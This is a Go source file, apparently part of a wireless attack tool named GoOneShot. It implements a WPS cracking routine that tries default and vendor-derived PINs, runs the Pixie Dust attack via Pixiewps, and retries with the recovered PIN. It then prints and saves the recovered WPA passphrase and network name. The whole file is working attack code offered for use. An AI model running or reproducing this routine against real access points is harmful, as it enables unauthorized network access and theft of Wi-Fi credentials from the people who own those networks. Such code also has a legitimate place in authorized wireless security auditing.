package attack

import (
	"fmt"
	"strconv"
	"strings"

	"GoOneShot/internal/report"
	"GoOneShot/internal/ui"
	"GoOneShot/internal/wps"
)

// SingleConnection runs one connection attempt / Pixie Dust / PBC flow.
func (c *Companion) SingleConnection(bssid, pin string, pixiemode, pbcMode, showpixiecmd, pixieforce, storePinOnFail bool) bool {
	verbose := c.printDebug
	if pin == "" {
		if pixiemode {
			if tPin, ok := report.LoadPin(c.pixiewpsDir, bssid); ok {
				if strings.ToLower(ui.Readln(ui.Prompt(ui.Ask, fmt.Sprintf("Use previously calculated PIN %s? [n/Y] ", tPin)))) != "n" {
					pin = tPin
				}
			}
			if pin == "" {
				pin = c.gen.GetLikely(bssid)
				if pin == "" {
					pin = "12345670"
				}
			}
		} else if !pbcMode {
			pin = c.promptWpspin(bssid)
			if pin == "" {
				pin = "12345670"
			}
		}
	}

	if pbcMode {
		c.wpsConnection(bssid, "", pixiemode, true, verbose)
		bssid = c.status.Bssid
		pin = "<PBC mode>"
	} else {
		c.wpsConnection(bssid, pin, pixiemode, false, verbose)
		if storePinOnFail && Interrupted() {
			fmt.Println("\nAborting…")
			report.SavePin(c.pixiewpsDir, bssid, pin)
			return false
		}
	}

	// recordOutcome logs whether this network was cracked or failed, so the
	// scanner can show it in the networks table. We skip it for PBC (no fixed
	// target) and when the user interrupted (that is not a real failure).
	recordOutcome := func(ok bool) {
		if pbcMode || bssid == "" || Interrupted() {
			return
		}
		result := "failed"
		switch {
		case ok:
			result = "success"
		case c.status.Status == "WPS_LOCKED":
			result = "locked"
		case c.status.Status == "WPS_TIMEOUT":
			// Associated but the WPS exchange never progressed (no M1 / stuck):
			// usually a too-weak link or a disabled external registrar.
			result = "weak"
		}
		report.RecordAttempt(c.reportsDir, bssid, c.status.Essid, result, c.status.LastMMsg)
	}

	switch {
	case c.status.Status == "GOT_PSK":
		c.credentialPrint(pin, c.status.WpaPsk, c.status.Essid)
		if c.saveResult {
			report.SaveCredentials(c.reportsDir, bssid, c.status.Essid, pin, c.status.WpaPsk)
		}
		if !pbcMode {
			report.RemovePin(c.pixiewpsDir, bssid)
		}
		recordOutcome(true)
		return true
	case pixiemode:
		if c.pixie.GotAll() {
			c.printWithIndicators("*", "Running Pixiewps…")
			if newPin, ok := c.pixie.Run(showpixiecmd, pixieforce); ok {
				// The recursive attempt records its own outcome.
				return c.SingleConnection(bssid, newPin, false, false, false, false, true)
			}
			recordOutcome(false)
			return false
		}
		ui.Warnf("Not enough data to run Pixie Dust attack")
		recordOutcome(false)
		return false
	default:
		if storePinOnFail {
			report.SavePin(c.pixiewpsDir, bssid, pin)
		}
		recordOutcome(false)
		return false
	}
}

func (c *Companion) promptWpspin(bssid string) string {
	all := append(append([]wps.SuggestedPin{}, c.pinList...), c.gen.GetSuggestedFull(bssid, c.essid)...)
	// Dedup (pinList may overlap with algorithmic candidates).
	seen := make(map[string]bool)
	var pins []wps.SuggestedPin
	for _, p := range all {
		if p.Pin != "" && !seen[p.Pin] {
			seen[p.Pin] = true
			pins = append(pins, p)
		}
	}
	// For the interactive prompt, show only HIGH + MED candidates.
	// LOW-confidence (no OUI match) PINs are only useful in blind auto/bruteforce.
	var filtered []wps.SuggestedPin
	for _, p := range pins {
		if p.Confidence == "LOW" {
			continue
		}
		filtered = append(filtered, p)
	}
	if len(filtered) == 0 {
		filtered = pins
	}
	switch {
	case len(filtered) > 1:
		fmt.Printf("PINs generated for %s:\n", bssid)
		fmt.Printf("%-3s %-10s %-8s %s\n", "#", "PIN", "Conf", "Name")
		for i, p := range filtered {
			conf := p.Confidence
			if conf == "" {
				conf = "MED"
			}
			fmt.Printf("%-3s %-10s %-8s %s\n", fmt.Sprintf("%d)", i+1), p.Pin, conf, p.Name)
		}
		for {
			s := ui.Readln("Select the PIN: ")
			n, err := strconv.Atoi(s)
			if err == nil && n >= 1 && n <= len(filtered) {
				return filtered[n-1].Pin
			}
			fmt.Println("Invalid number")
		}
	case len(filtered) == 1:
		ui.Infof("The only probable PIN is selected: %s", filtered[0].Name)
		return filtered[0].Pin
	default:
		return ""
	}
}

func (c *Companion) credentialPrint(wpsPin, wpaPsk, essid string) {
	fmt.Println(ui.Box("Credentials", []string{
		fmt.Sprintf("WPS PIN : %s", wpsPin),
		fmt.Sprintf("WPA PSK : %s", wpaPsk),
		fmt.Sprintf("SSID    : %s", essid),
	}))
}
